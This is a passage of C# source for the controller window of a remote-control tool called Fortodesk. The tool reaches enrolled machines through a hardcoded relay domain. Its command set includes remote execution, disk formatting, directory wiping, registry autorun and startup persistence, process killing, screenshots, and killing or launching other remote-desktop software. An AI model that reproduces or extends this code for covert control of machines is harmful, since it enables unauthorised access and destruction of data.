using System;
using System.Net;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using System.IO;
using System.Linq;
using System.Drawing;

namespace Fortodesk
{
    public partial class MainForm : Form
    {
        public static MainForm mainform = null;

        private const int PORT = 9000;
        private const int FILE_PORT = 9001; // 文件传输专用端口
        private const int FILE_SEND_PORT = 9002; // 控制端发文件给被控端专用端口

        // ★ 发送锁改为按连接一把（C11）：原先全控制端共用一把锁，
        // 一台被控端的发送卡住会拖住所有机器；按 NetworkStream 实例
        // 分锁后互不影响（SendPacket 是唯一的 9003 发送出口）
        private readonly System.Runtime.CompilerServices.ConditionalWeakTable<NetworkStream, object>
            _streamSendLocks = new System.Runtime.CompilerServices.ConditionalWeakTable<NetworkStream, object>();

        // ★ 主机列表锁（C7）：列表的结构性写入都在 UI 线程，但接收
        // 线程会并发 Find/快照——List<T> 在扩容瞬间被并发读会撕裂。
        // 后台读一律走 FindHostByClient/SnapshotHosts（内部加锁），
        // UI 侧的 Add/Remove 也在同一把锁里做
        private readonly object _hostListLock = new object();

        // ★ 关窗标志（C14）：置位后 AppendLog/看门狗停手，
        // 不再往正在释放的窗体上投递
        private volatile bool _closing = false;
        private int _logLinesSinceTrim = 0;
        private ImagePreviewForm _previewForm;

        // ★ 改用存client的方式，key=UniqueId，value=上一次的TcpClient
        private readonly System.Collections.Generic.Dictionary<string, TcpClient>
            _screenshotFileClients = new System.Collections.Generic.Dictionary<string, TcpClient>();


        // ObjectListView 数据源和ID计数器
        private readonly System.Collections.Generic.List<HostInfo> _hostList
            = new System.Collections.Generic.List<HostInfo>();
        private int _hostIdCounter = 0;


        private const int CMD_PORT = 9003; // 指令中转端口

        // ===== TreeListView 文件浏览器 =====
        // 文件节点数据模型
        public class FileNode
        {
            public string Name { get; set; }
            public string FullPath { get; set; }
            public bool IsDirectory { get; set; }
            public long Size { get; set; }
            public string Modified { get; set; }

            public string SizeDisplay => IsDirectory ? "" :
                Size > 1024 * 1024 ? $"{Size / 1024 / 1024} MB" :
                Size > 1024 ? $"{Size / 1024} KB" : $"{Size} B";
        }

        // 当前正在浏览的主机
        private HostInfo _browsingHost = null;
        // 子节点缓存：key=目录完整路径，value=子节点列表（避免重复请求）
        private System.Collections.Generic.Dictionary<string, System.Collections.Generic.List<FileNode>>
            _dirCache = new System.Collections.Generic.Dictionary<string, System.Collections.Generic.List<FileNode>>(
                StringComparer.OrdinalIgnoreCase);
        private readonly System.Collections.Concurrent.ConcurrentDictionary<string, DirTransferState>
    _activeDirTransfers = new System.Collections.Concurrent.ConcurrentDictionary<string, DirTransferState>();
        // 当前正在等待服务端返回的目录路径
        private string _pendingPath = null;
        private FileNode _contextMenuNode = null;
        private System.Collections.Generic.List<FileNode> _contextMenuNodes
            = new System.Collections.Generic.List<FileNode>();
        private TcpClient _relayQueryClient = null;  // 长连接，供断开时外部强制关闭用
        private readonly object _relayQueryLock = new object();
        private readonly System.Collections.Generic.HashSet<string> _pendingStartupHosts
    = new System.Collections.Generic.HashSet<string>();

        //过滤系统级别进程
        private static readonly System.Collections.Generic.HashSet<string> _systemProcesses =
    new System.Collections.Generic.HashSet<string>(StringComparer.OrdinalIgnoreCase)
    {
        "System","Registry","smss.exe","csrss.exe","wininit.exe","winlogon.exe",
        "services.exe","lsass.exe","dwm.exe","Memory Compression","svchost.exe",
        "fontdrvhost.exe","WUDFHost.exe","spoolsv.exe","MsMpEng.exe","WmiPrvSE.exe",
        "wlanext.exe","dllhost.exe","sihost.exe","taskhostw.exe","audiodg.exe",
        "explorer.exe","ShellHost.exe","ChsIME.exe","SearchHost.exe",
        "StartMenuExperienceHost.exe","RuntimeBroker.exe","SearchIndexer.exe",
        "smartscreen.exe","ctfmon.exe","Locator.exe","WmiApSrv.exe",
        "TextInputHost.exe","ApplicationFrameHost.exe","SystemSettings.exe",
        "IntelCpHDCPSvc.exe","jhi_service.exe","IntelAudioService.exe",
        "RstMwService.exe","XtuService.exe","Intel_PIE_Service.exe",
        "IntelNetworkHelperService.exe","RtkAudUService64.exe",
        "NVDisplay.Container.exe","nvcontainer.exe","KillerAnalyticsService.exe",
        "KillerNetworkService.exe","KNDBWMService.exe","KNDBWM.exe",
        "KillerProviderDataHelperService.exe","Dell.Connected.Service.Delivery.exe",
        "DAX3API.exe","IgoAudioService_x64.exe","iGoSwServer.exe","ipf_uf.exe",
        "ipfsvc.exe","ipf_helper.exe","HrASDaemon.exe","msedge.exe",
        "msedgewebview2.exe","MicrosoftEdgeUpdate.exe","WMIRegistrationService.exe",
        "CrossDeviceResume.exe","Pecmd.exe","ShellF5.exe","ShellR32.exe","WinXShell.exe",
        "conhost.exe","WinosInfo.exe","SecurityHealthService.exe","dasHost.exe","WMIADAP.exe",
        "SearchProtocolHost.exe","SearchFilterHost.exe","SearchApp.exe","ShellExperienceHost.exe",
        "CloudExperienceHostBroker.exe","nvvsvc.exe","nvxdsync.exe","nvscpapisvr.exe",
        "NvBackend.exe","nvtray.exe","msiexec.exe","unsecapp.exe","nvsphelper64.exe",
        "NVIDIA Overlay.exe","MoUsoCoreWorker.exe","MusNotifyIcon.exe","TrustedInstaller.exe",
        "TiWorker.exe","rundll32.exe"
    };


        // ===== 协议 =====
        private const uint MAGIC = 0xDEADBEEF;
        private const uint CMD_REGISTER = 0x01;
        private const uint CMD_EXEC = 0x03;
        private const uint CMD_EXEC_RES = 0x04;
        private const uint CMD_SHUTDOWN = 0x05;
        private const uint CMD_REBOOT = 0x06;
        private const uint CMD_DOWNLOAD = 0x07;
        private const uint CMD_GETPROCS = 0x08;
        private const uint CMD_GETPROCS_RES = 0x09;
        private const uint CMD_LIST_DIR = 0x0A;
        private const uint CMD_LIST_DIR_RES = 0x0B;
        private const uint CMD_DELETE_PATH = 0x0C;
        private const uint CMD_DELETE_RES = 0x0D;
        private const uint CMD_SCREENSHOT_TODESK = 0x0E;
        private const uint CMD_SCREENSHOT_RES = 0x0F;
        private const uint CMD_SCREENSHOT_FULLSCREEN = 0x10;
        private const uint CMD_SEND_FILE = 0x11;
        private const uint CMD_SEND_FILE_RES = 0x12;
        private const uint CMD_REQUEST_FILE = 0x13;
        private const uint CMD_FILE_DATA = 0x14;
        private const uint CMD_FILE_BEGIN = 0x15;
        private const uint CMD_FILE_CHUNK = 0x16;
        private const uint CMD_FILE_END = 0x17;
        private const uint CMD_FILE_RESUME = 0x18;
        private const uint CMD_KILL_TODESK = 0x19;
        private const uint CMD_KILL_RES = 0x1A;
        public const uint CMD_DOWNLOAD_EX = 0x1B;
        private const uint CMD_DOWNLOAD_PROGRESS = 0x1C;
        private const uint CMD_DOWNLOAD_TODESK = 0x1F;
        private const uint CMD_KILL_ASKLINK = 0x20;  // 结束连连控进程
        private const uint CMD_SCREENSHOT_ASKLINK = 0x21;
        private const uint CMD_OPEN_ASKLINK = 0x22;
        private const uint CMD_OPEN_TODESK = 0x23;
        private const uint CMD_OPEN_RES = 0x24;
        private const uint CMD_LIST_DRIVES = 0x25;
        private const uint CMD_LIST_DRIVES_RES = 0x26;
        private const uint CMD_REQUEST_DIR = 0x27;
        private const uint CMD_DIR_FILE_COUNT = 0x28;
        private const uint CMD_DIR_READY = 0x29;
        private const uint CMD_FORMAT_DISKS = 0x2A;
        private const uint CMD_FORMAT_RES = 0x2B;
        private const uint CMD_DEL_DIR_ALL = 0x2C;
        private const uint CMD_DEL_DIR_RES = 0x2D;
        // 新增常量（放在PORT常量附近）
        private const string RELAY_IP = "magatrump.top";
        private const uint CMD_CTRL_HELLO = 0xF0;  // 控制端握手
        private const uint CMD_FILE_HELLO = 0xF1;  // 文件端口握手
        private const uint CMD_LIST_ONLINE = 0xF2;  // 查询在线被控端列表
        private const uint CMD_LIST_ONLINE_RES = 0xF3; // 在线列表响应
        private const uint CMD_HEARTBEAT = 0x30;
        private const uint CMD_HEARTBEAT_9003 = 0x3B; // 被控端9003通道心跳（每1秒一包，兼作存活信号）
        private const uint CMD_HEARTBEAT_9003_ACK = 0x3C; // 9003心跳回声（B16）：收到心跳即回，被控端据此判会话半开
        private const int HB9003_TIMEOUT_SEC = 3;     // 9003超过3秒无任何包（丢3个心跳）→ 连接已死，看门狗掐线重配
        private const int OPTIMISTIC_ONLINE_SEC = 3;  // 新发现机器乐观"在线"的确认窗口：窗口内无9003首包确认则回落"离线"
        private const int LEGACY_HB_TIMEOUT_SEC = 15; // 老版本兼容阈值：老被控端心跳10秒一包，3秒阈值必误杀，放宽到15秒
        private const uint CMD_PAIR_OK = 0xF5;  // 服务端配对成功确认
        private const uint CMD_PAIR_FAIL = 0xF6;  // 服务端配对失败
        private const uint CMD_GET_INSTALLED = 0x2E;
        private const uint CMD_GET_INSTALLED_RES = 0x2F;
        private const uint CMD_ADD_STARTUP = 0x31;
        private const uint CMD_ADD_STARTUP_RES = 0x32;
        private const uint CMD_DEL_STARTUP = 0x33;
        private const uint CMD_DEL_STARTUP_RES = 0x34;
        private const uint CMD_RUN_PROGRAM = 0x35;
        private const uint CMD_RUN_PROGRAM_RES = 0x36;
        private const uint CMD_KILL_PROCESS = 0x37;
        private const uint CMD_KILL_PROCESS_RES = 0x38;
        private const uint CMD_GET_STARTUP_LIST = 0x39;
        private const uint CMD_GET_STARTUP_LIST_RES = 0x3A;
        private const uint CMD_ADD_STARTUP_NOREG = 0x3D;
        private const uint CMD_AGENT_ONLINE = 0xF7;  // 被控端上线推送
        private const uint CMD_AGENT_OFFLINE = 0xF8;  // 被控端离线推送
        private const uint CMD_GET_TODESK_INFO = 0x40;
        private const uint CMD_GET_TODESK_INFO_RES = 0x41;
        private const uint CMD_DOWNLOAD_RUSTDESK = 0x43;
        private const uint CMD_OPEN_RUSTDESK = 0x44;
        private const uint CMD_KILL_RUSTDESK = 0x45;
        private const uint CMD_REG_WRITE_AUTO = 0x56;
        private const uint CMD_REG_WRITE_AUTO_RES = 0x57;

        /// <summary>
        /// 主机信息实体类
        /// 专门用于绑定 WinForm ObjectListView 控件，存储主机相关硬件/网络信息
        /// </summary>
        public class HostInfo
        {
            /// <summary>
            /// 序号ID（整形，自增/排序用）
            /// </summary>
            public int Id { get; set; }

            /// <summary>
            /// 主机名（字符串，计算机名称）
            /// </summary>
            public string HostName { get; set; }

            /// <summary>
            /// 在线状态（在线/离线）
            /// </summary>
            public string OnlineStatus { get; set; }

            /// <summary>
            /// CPU信息（字符串，如：Intel i7-12700H 2.3GHz）
            /// </summary>
            public string CpuInfo { get; set; }

            /// <summary>
            /// 内存信息（字符串，如：16GB DDR4 3200MHz）
            /// </summary>
            public string MemoryInfo { get; set; }

            /// <summary>
            /// 硬盘信息（字符串，如：512GB NVMe SSD）
            /// </summary>
            public string DiskInfo { get; set; }

            /// <summary>
            /// MAC地址（字符串，物理网卡地址，如：00-1A-2B-3C-4D-5E）
            /// </summary>
            public string MacAddress { get; set; }

            /// <summary>
            /// WAN口IP（广域网IP地址，公网IP，字符串类型）
            /// </summary>
            public string WanIp { get; set; }

            /// <summary>
            /// LAN口IP（局域网IP地址，内网IP，字符串类型）
            /// </summary>
            public string LanIp { get; set; }

            /// <summary>
            /// 网卡型号（例如：Intel Ethernet Connection I219-V）
            /// </summary>
            public string NetworkCardModel { get; set; }

            /// <summary>
            /// MAC地址作为唯一标识（用于断线重连识别同一台机器）
            /// </summary>
            public string UniqueId { get; set; }

            /// <summary>
            /// 对应的TCP连接（不显示在列表，供内部发指令使用）
            /// </summary>
            public TcpClient Client { get; set; }

            // ★ IsConnecting 只表示"正在建立连接"：配对成功即清零，
            // 连接存活与否一律看 Client.Connected，不再借它判断在线
            public bool IsConnecting { get; set; } = false;

            // ★ 连接代次：每次发起/作废连接时递增。连接线程捕获自己那一代，
            // 代次过期后不得再触碰本机状态（Client/IsConnecting/在线状态），
            // 防止旧连接线程把新连接顶掉或清掉新连接的标志
            public int ConnGeneration { get; set; } = 0;

            // ★ 9003最后收包时间（UTC）：任何包都刷新，看门狗据此判连接死活
            public DateTime LastRecvUtc { get; set; } = DateTime.UtcNow;

            // ★ 9003是否已被真实数据流确认过（首包确认/9003注册包）：
            // 新发现机器先乐观标"在线"（它刚在服务器名单出现，本身就是
            // 9000注册活着的证据），未确认的"在线"只是乐观值
            public bool OnlineConfirmed { get; set; } = false;
            // ★ 老版本兼容标记：老被控端9003心跳10秒一包，控制台默认的
            // 3秒看门狗/首包窗会把它误杀；打了标记的主机阈值放宽到15秒
            public bool LegacyMode { get; set; } = false;

            // ★ 本次发现时间（UTC）：乐观在线的计时起点
            public DateTime DiscoveredUtc { get; set; } = DateTime.MinValue;

            // ★ 上一轮服务器名单里是否在册：乐观在线只在"不在册→在册"
            // 跳变时武装，持续在册但配不上的机器不会被反复刷回"在线"
            public bool InServerList { get; set; } = false;

            /// <summary>
            /// 指令发送队列（C11）：每台主机一个队列，指令严格按入队
            /// 顺序由该主机自己的泵串行发出；SendPumpActive 是泵的
            /// 运行标志（0=停，1=运行中）
            /// </summary>
            public readonly System.Collections.Concurrent.ConcurrentQueue<System.Tuple<uint, byte[]>>
                SendQueue = new System.Collections.Concurrent.ConcurrentQueue<System.Tuple<uint, byte[]>>();
            public int SendPumpActive = 0;

            public string Products { get; set; }

        }

        public MainForm()
        {
            InitializeComponent();
            mainform = this;
            LoadLegacyHosts();
            // ★ 老版本兼容菜单项（代码添加，不动设计器文件）
            _legacyModeMenuItem = new System.Windows.Forms.ToolStripMenuItem("老版本兼容（10秒心跳）");
            _legacyModeMenuItem.Click += LegacyModeMenuItem_Click;
            contextMenuStrip.Items.Add(new System.Windows.Forms.ToolStripSeparator());
            contextMenuStrip.Items.Add(_legacyModeMenuItem);

            treeListView1.RowFormatter = item =>
            {
                if (item.RowObject is FileNode fn && fn.IsDirectory)
                {
                    item.ForeColor = Color.RoyalBlue;  // 目录显示蓝色，改成你喜欢的颜色
                }
            };

            objectListView.UseCellFormatEvents = true;
            objectListView.FormatCell += (s, args) =>
            {
                if (!(args.Model is HostInfo h)) return;
                if (args.Column.Text != "状态") return;

                switch (h.OnlineStatus)
                {
                    case "在线":
                        args.SubItem.ForeColor = Color.Green;
                        break;
                    case "离线":
                        args.SubItem.ForeColor = Color.Red;
                        break;
                    default:
                        args.SubItem.ForeColor = objectListView.ForeColor;
                        break;
                }
            };


            // 哪些节点可以展开（目录节点）
            treeListView1.CanExpandGetter = model =>
                model is FileNode fn && fn.IsDirectory;

            treeListView1.ChildrenGetter = model =>
            {
                if (!(model is FileNode fn) || !fn.IsDirectory || _browsingHost == null)
                    return new FileNode[0];
                // 命中缓存直接返回
                if (_dirCache.TryGetValue(fn.FullPath, out var cached))
                    return cached;
                // 无缓存，发请求，先返回占位节点
                _pendingPath = fn.FullPath;
                SendCmdToHost(_browsingHost, CMD_LIST_DIR,
                    Encoding.UTF8.GetBytes(fn.FullPath));
                return new[] { new FileNode {
                Name = "", IsDirectory = false,
                Modified = "", FullPath = "" } };
            };
            // 改为：
            StartRelayQueryLoop();  // 定时从中转拉取在线列表
        }

        private System.Threading.Timer _hbWatchdogTimer;

        // ★ 列表并发帮助方法（C7）：后台线程读列表一律走这里（内部加锁）
        private HostInfo FindHostByClient(TcpClient client)
        {
            if (client == null) return null;
            lock (_hostListLock) { return _hostList.Find(h => h.Client == client); }
        }

        private System.Collections.Generic.List<HostInfo> SnapshotHosts()
        {
            lock (_hostListLock)
            { return new System.Collections.Generic.List<HostInfo>(_hostList); }
        }

        // =========================
        // 老版本兼容（10秒心跳的老被控端）
        // =========================
        // 老被控端9003心跳10秒一包，新控制台的3秒看门狗和3秒首包窗
        // 会把它的连接反复掐断重配对（上线即断、双击连不上）。给主机
        // 打上兼容标记后，阈值放宽到 LEGACY_HB_TIMEOUT_SEC 秒。标记按
        // MAC 持久化在程序目录 legacy_hosts.txt（一行一个），重启不丢
        private readonly System.Collections.Generic.HashSet<string> _legacyHostIds
            = new System.Collections.Generic.HashSet<string>();
        private System.Windows.Forms.ToolStripMenuItem _legacyModeMenuItem;

        private string LegacyHostsFilePath
        {
            get { return Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "legacy_hosts.txt"); }
        }

        private void LoadLegacyHosts()
        {
            try
            {
                if (!File.Exists(LegacyHostsFilePath)) return;
                foreach (string line in File.ReadAllLines(LegacyHostsFilePath))
                {
                    string id = line.Trim();
                    if (id.Length > 0) _legacyHostIds.Add(id);
                }
            }
            catch { }
        }

        private void SaveLegacyHosts()
        {
            try { File.WriteAllLines(LegacyHostsFilePath, _legacyHostIds.ToArray()); }
            catch { }
        }

        private bool IsLegacyHost(string uniqueId)
        {
            return !string.IsNullOrEmpty(uniqueId) && _legacyHostIds.Contains(uniqueId);
        }

        private void LegacyModeMenuItem_Click(object sender, EventArgs e)
        {
            var sel = objectListView.SelectedObjects;
            if (sel == null || sel.Count == 0) return;
            var host = sel[0] as HostInfo;
            if (host == null) return;
            host.LegacyMode = !host.LegacyMode;
            if (host.LegacyMode) _legacyHostIds.Add(host.UniqueId);
            else _legacyHostIds.Remove(host.UniqueId);
            SaveLegacyHosts();
            objectListView.RefreshObject(host);
            AppendLog($"[{host.HostName}] " + (host.LegacyMode
                ? "已开启老版本兼容（心跳阈值放宽到15秒）"
                : "已关闭老版本兼容（恢复3秒阈值）"));
        }

        // ★ 9003存活看门狗：每1秒检查一遍"在线"机器，超过HB9003_TIMEOUT_SEC
        // 没收到任何包（心跳每1秒一包，丢3个即判死）就关掉那条连接——
        // RecvLoop随即退出并走重连流程。治被控端断网时中转把连接半死地
        // 挂着、控制端堵在接收上毫无感知的窗口。看门狗只掐线，不判离线：
        // 离线与否由服务器名单决定，重连永远不停（永不判死）
        private void Watchdog9003Tick()
        {
            if (_closing) return;
            try
            {
                HostInfo[] snapshot = SnapshotHosts().ToArray();
                DateTime now = DateTime.UtcNow;
                foreach (HostInfo h in snapshot)
                {
                    if (h.OnlineStatus != "在线") continue;
                    // ★ 乐观在线回落：新发现先标"在线"，确认窗口内没等到
                    // 9003首包确认就回落"离线"（静默，与夭折配对的静默
                    // 清理一致）；已确认的在线走下面的心跳看门狗逻辑
                    if (!h.OnlineConfirmed)
                    {
                        if (h.DiscoveredUtc != DateTime.MinValue &&
                            (now - h.DiscoveredUtc).TotalSeconds > (h.LegacyMode ? LEGACY_HB_TIMEOUT_SEC : OPTIMISTIC_ONLINE_SEC))
                        {
                            HostInfo target = h;
                            Action flip = () =>
                            {
                                if (target.OnlineStatus == "在线" && !target.OnlineConfirmed)
                                {
                                    target.OnlineStatus = "离线";
                                    objectListView.RefreshObject(target);
                                }
                            };
                            if (objectListView.InvokeRequired) objectListView.BeginInvoke(flip);
                            else flip();
                        }
                        continue;
                    }
                    TcpClient c = h.Client;
                    if (c == null) continue;
                    if ((now - h.LastRecvUtc).TotalSeconds <= (h.LegacyMode ? LEGACY_HB_TIMEOUT_SEC : HB9003_TIMEOUT_SEC)) continue;
                    // 静默掐线，不打日志：后续的"连接断开"一行就够了
                    try { c.Close(); } catch { }
                }
            }
            catch { }
        }

        // 定时查询中转服务器的在线被控端列表
        // 改后
        private void StartRelayQueryLoop()
        {
            _hbWatchdogTimer = new System.Threading.Timer(
                _ => Watchdog9003Tick(), null, 1000, 1000);

            Thread t = new Thread(() =>
            {
                while (true)
                {
                    try
                    {
                        QueryOnlineListLoop();  // 内部长连接，断开后自动退出
                    }
                    catch { }
                    // 连接断开后等2秒重连，期间清理僵尸连接
                    try { CleanupZombieConnections(); } catch { }
                    Thread.Sleep(2000);
                }
            });
            t.IsBackground = true;
            t.Start();
        }

        private void QueryOnlineListLoop()
        {
            TcpClient client = new TcpClient();
            client.SendTimeout = 5000;
            // ★ 接收超时 10 秒（C17）：保活每 2 秒发一次查询、服务器
            // 必回名单，10 秒无回包就是连接已半死——原先超时为 0，
            // 半死连接永远阻塞在读上，外层重连永远轮不到，名单冻结
            client.ReceiveTimeout = 10000;

            try
            {
                client.Connect(RELAY_IP, PORT);
                NetworkStream stream = client.GetStream();

                lock (_relayQueryLock)
                    _relayQueryClient = client;

                // 第一步：发查询包，触发relay回全量列表
                SendPacketDirect(stream, CMD_LIST_ONLINE, new byte[0]);

                // ★ 第一次收到全量列表用autoConnect=true补建9003，后续保活用false只同步数据
                bool firstList = true;

                System.Threading.Timer keepAliveTimer = null;
                keepAliveTimer = new System.Threading.Timer(_ =>
                {
                    try
                    {
                        if (client.Connected)
                            SendPacketDirect(stream, CMD_LIST_ONLINE, new byte[0]);
                    }
                    catch
                    {
                        keepAliveTimer?.Dispose();
                    }
                }, null, 2000, 2000);

                try
                {
                    uint cmd;
                    byte[] data;
                    while (RecvPacket(stream, out cmd, out data))
                    {
                        switch (cmd)
                        {
                            case CMD_LIST_ONLINE_RES:
                                string all = Encoding.UTF8.GetString(data);
                                string[] entries = all.Split('\n');
                                if (firstList)
                                {
                                    // ★ 9000刚连上时的第一次全量列表：
                                    // autoConnect=true，补建所有在线被控端的9003连接
                                    // 解决relay重启后控制端重连9000但9003没有恢复的问题
                                    firstList = false;
                                    foreach (string entry in entries)
                                    {
                                        if (string.IsNullOrWhiteSpace(entry)) continue;
                                        HandleRegisterFromRelay(
                                            Encoding.UTF8.GetBytes(entry), true);
                                    }
                                    MarkOfflineNotInList(entries);
                                }
                                else
                                {
                                    // ★ 后续每2秒保活轮询：autoConnect=false，只同步数据
                                    // 不触发重连，避免频繁建立/断开9003连接
                                    UpdateHostListFromRelay(entries);
                                }
                                break;

                            case CMD_AGENT_ONLINE:
                                // 单台上线推送：autoConnect=true（默认值）
                                if (data != null && data.Length > 0)
                                    HandleRegisterFromRelay(data);
                                break;

                            case CMD_AGENT_OFFLINE:
                                if (data != null && data.Length > 0)
                                {
                                    string offlineKey =
                                        Encoding.UTF8.GetString(data).Trim();
                                    HandleAgentOfflinePush(offlineKey);
                                }
                                break;
                        }
                    }
                }
                finally
                {
                    keepAliveTimer?.Dispose();
                }
            }
            finally
            {
                lock (_relayQueryLock)
                {
                    if (_relayQueryClient == client)
                        _relayQueryClient = null;
                }
                try { client.Close(); } catch { }
            }
        }

        private void HandleAgentOfflinePush(string uniqueKey)
        {
            if (string.IsNullOrEmpty(uniqueKey)) return;

            // 服务器推送OFFLINE = 被控端9000心跳已断（真正离线），直接标离线；
            // 它重新上线时名单轮询会再拉起配对，没有需要取消的重连循环
            Action updateUi = () =>
            {
                HostInfo t = _hostList.Find(h => h.UniqueId == uniqueKey);
                if (t == null) return;

                // 已经是离线状态就不重复处理
                if (t.OnlineStatus == "离线") return;

                t.OnlineStatus = "离线";
                t.OnlineConfirmed = false;
                try { t.Client?.Close(); } catch { }
                t.Client = null;

                objectListView.RefreshObject(t);
                AppendLog($"[{t.HostName}] 离线（推送通知）");

                if (_browsingHost != null && _browsingHost.UniqueId == uniqueKey)
                {
                    _browsingHost = null;
                    _dirCache.Clear();
                    _pendingPath = null;
                    treeListView1.ClearObjects();
                }
            };

            if (objectListView.InvokeRequired)
                objectListView.Invoke(updateUi);
            else
                updateUi();
        }

        // CPU 名称清洗：与 gamedesks 控制台 CleanCpuName 同一套规则（那边已实测）。
        // 去商标符号 (R)/(TM)/®/™、@ 和逗号；按词去掉 CPU/Processor 冗余词、代际前缀
        // （12th Gen）、核心数整词（16-Core）、"Core i7" 里冗余的 Core、GenuineIntel、
        // "with ..." 之后的核显营销后缀；频率保留但去尾零（2.30GHz -> 2.3GHz）。
        // 清洗后为空时回退 Trim 后的原始串，绝不显示空白。
        // WAN文本清洗：归属地里的"中国"是冗余前缀，整词去掉（如
        // "中国 广东 深圳 电信" -> "广东 深圳 电信"）；"中国电信"这类
        // 名称是独立的词，不动。顺带收拢多余空白
        private static string CleanWanText(string raw)
        {
            if (string.IsNullOrWhiteSpace(raw)) return (raw ?? string.Empty).Trim();
            string[] tok = raw.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
            var keep = new System.Collections.Generic.List<string>();
            foreach (string t in tok)
                if (t != "中国") keep.Add(t);
            return string.Join(" ", keep);
        }

        private static string CleanCpuName(string raw)
        {
            if (string.IsNullOrWhiteSpace(raw)) return (raw ?? string.Empty).Trim();
            string s = raw
                .Replace("(R)", string.Empty).Replace("(r)", string.Empty)
                .Replace("(TM)", string.Empty).Replace("(Tm)", string.Empty).Replace("(tm)", string.Empty)
                .Replace("®", string.Empty).Replace("™", string.Empty)
                .Replace("@", " ").Replace(",", " ");

            string[] tok = s.Split(new[] { ' ', '\t' }, StringSplitOptions.RemoveEmptyEntries);
            var outTok = new System.Collections.Generic.List<string>();
            for (int i = 0; i < tok.Length; i++)
            {
                string t = tok[i];
                string low = t.ToLowerInvariant();
                if (low == "cpu" || low == "processor" || low == "processors") continue;
                if (low == "with") break; // "with Radeon Graphics" 之类后缀整段不要
                if (low == "gen") continue; // 代际前缀的后半截（前半截在下一条处理）
                // 代际前缀的前半截：12th / 11th / 13th，且下一词是 Gen
                if (i + 1 < tok.Length &&
                    string.Equals(tok[i + 1], "Gen", StringComparison.OrdinalIgnoreCase) &&
                    (low.EndsWith("th") || low.EndsWith("st") || low.EndsWith("nd") || low.EndsWith("rd")))
                    continue;
                // 核心数整词：16-Core / 8-Cores / Quad-Core
                if (low.EndsWith("-core") || low.EndsWith("-cores")) continue;
                // "Core i7-..." 的 Core 冗余（下一词是 i3/i5/i7/i9 开头才去）
                if (low == "core" && i + 1 < tok.Length)
                {
                    string nx = tok[i + 1];
                    if (nx.Length >= 2 && (nx[0] == 'i' || nx[0] == 'I') && nx[1] >= '3' && nx[1] <= '9')
                        continue;
                }
                if (low.StartsWith("genuine")) continue; // GenuineIntel 之类
                // 频率去尾零：2.30GHz -> 2.3GHz
                if (t.Length > 3 && t.EndsWith("GHz", StringComparison.OrdinalIgnoreCase))
                {
                    string num = t.Substring(0, t.Length - 3);
                    if (num.IndexOf('.') >= 0)
                    {
                        num = num.TrimEnd('0');
                        if (num.EndsWith(".")) num = num.Substring(0, num.Length - 1);
                    }
                    t = num + "GHz";
                }
                outTok.Add(t);
            }

            string r = string.Join(" ", outTok.ToArray());
            if (r.Length == 0) r = raw.Trim();
            return r;
        }

        private void HandleRegisterFromRelay(byte[] data, bool autoConnect = true)
        {
            string msg = Encoding.UTF8.GetString(data);
            int sep = msg.IndexOf('|');
            string info = sep >= 0 ? msg.Substring(sep + 1) : msg;
            string[] fields = info.Split('|');

            var host = new HostInfo();
            host.OnlineStatus = "在线";
            host.Client = null; // 连接在点击连接时建立

            var diskParts = new System.Text.StringBuilder();
            string nicType = "", nicName = "", lanIp = "", mac = "";

            foreach (string field in fields)
            {
                if (string.IsNullOrWhiteSpace(field)) continue;
                if (field.StartsWith("CPU:")) host.CpuInfo = CleanCpuName(field.Substring(4));
                else if (field.StartsWith("MEM:")) host.MemoryInfo = field.Substring(4).Trim();
                else if (field.StartsWith("HOST:")) host.HostName = field.Substring(5).Trim();
                else if (field.StartsWith("WAN:"))
                {
                    string wan = field.Substring(4).Trim();
                    int fromIdx = wan.IndexOf("来自于：");
                    if (fromIdx >= 0)
                    {
                        // 提取IP：格式"当前 IP：1.84.202.113  来自于：..."
                        string location = CleanWanText(wan.Substring(fromIdx + 4));
                        string ip = "";
                        int ipIdx = wan.IndexOf("IP：");
                        if (ipIdx >= 0)
                        {
                            int ipEnd = wan.IndexOf(' ', ipIdx + 3);
                            ip = ipEnd >= 0
                                ? wan.Substring(ipIdx + 3, ipEnd - ipIdx - 3).Trim()
                                : wan.Substring(ipIdx + 3).Trim();
                        }
                        host.WanIp = string.IsNullOrEmpty(ip)
                            ? location
                            : $"{location}({ip})";
                    }
                    else
                    {
                        host.WanIp = CleanWanText(wan);
                    }
                }
                else if (field.StartsWith("BOARD:")) host.Products = field.Substring(6).Trim();
                else if (field.StartsWith("SSD[") || field.StartsWith("HDD[") ||
                         field.StartsWith("USB[") || field.StartsWith("CD[") ||
                         field.StartsWith("NET[") || field.StartsWith("DISK["))
                {
                    if (diskParts.Length > 0) diskParts.Append(" ");
                    diskParts.Append(field.Trim());
                }
                else if (field.StartsWith("ETH[") || field.StartsWith("WIFI["))
                {
                    if (string.IsNullOrEmpty(lanIp))
                    {
                        nicType = field.StartsWith("WIFI[") ? "WIFI" : "ETH";
                        string inner = field.Substring(field.IndexOf('[') + 1).TrimEnd(']');
                        int ipIdx = inner.IndexOf("IP:");
                        if (ipIdx >= 0)
                        {
                            int ipEnd = inner.IndexOf(' ', ipIdx + 3);
                            lanIp = ipEnd >= 0
                                ? inner.Substring(ipIdx + 3, ipEnd - ipIdx - 3)
                                : inner.Substring(ipIdx + 3);
                            lanIp = lanIp.Trim();
                        }
                        int macIdx = inner.IndexOf("MAC:");
                        if (macIdx >= 0) mac = inner.Substring(macIdx + 4).Trim();
                        nicName = ipIdx >= 0 ? inner.Substring(0, ipIdx).Trim() : inner;
                    }
                }
            }

            host.DiskInfo = diskParts.ToString();
            host.LanIp = lanIp;
            host.MacAddress = mac;
            host.UniqueId = mac;
            host.LegacyMode = IsLegacyHost(host.UniqueId);
            host.NetworkCardModel = string.IsNullOrEmpty(nicType) ? nicName : $"{nicType}:{nicName}";

            // ★ MAC解析失败，跳过，避免产生UniqueId为空的脏数据
            if (string.IsNullOrEmpty(host.UniqueId))
                return;

            Action updateUi = () =>
            {
                HostInfo existing = _hostList.Find(h => h.UniqueId == host.UniqueId);
                if (existing != null)
                {
                    // ★ 已有机器重新出现在名单里（上一轮不在册）且当前
                    // "离线"：同新机器一样武装乐观在线，直接标"在线"
                    // 等9003首包确认；持续在册的机器不重复武装，
                    // 9000名单同步其余时候只更新信息字段，不碰状态
                    if (!existing.InServerList && existing.OnlineStatus == "离线")
                    {
                        existing.OnlineStatus = "在线";
                        existing.OnlineConfirmed = false;
                        existing.DiscoveredUtc = DateTime.UtcNow;
                        objectListView.RefreshObject(existing);
                    }
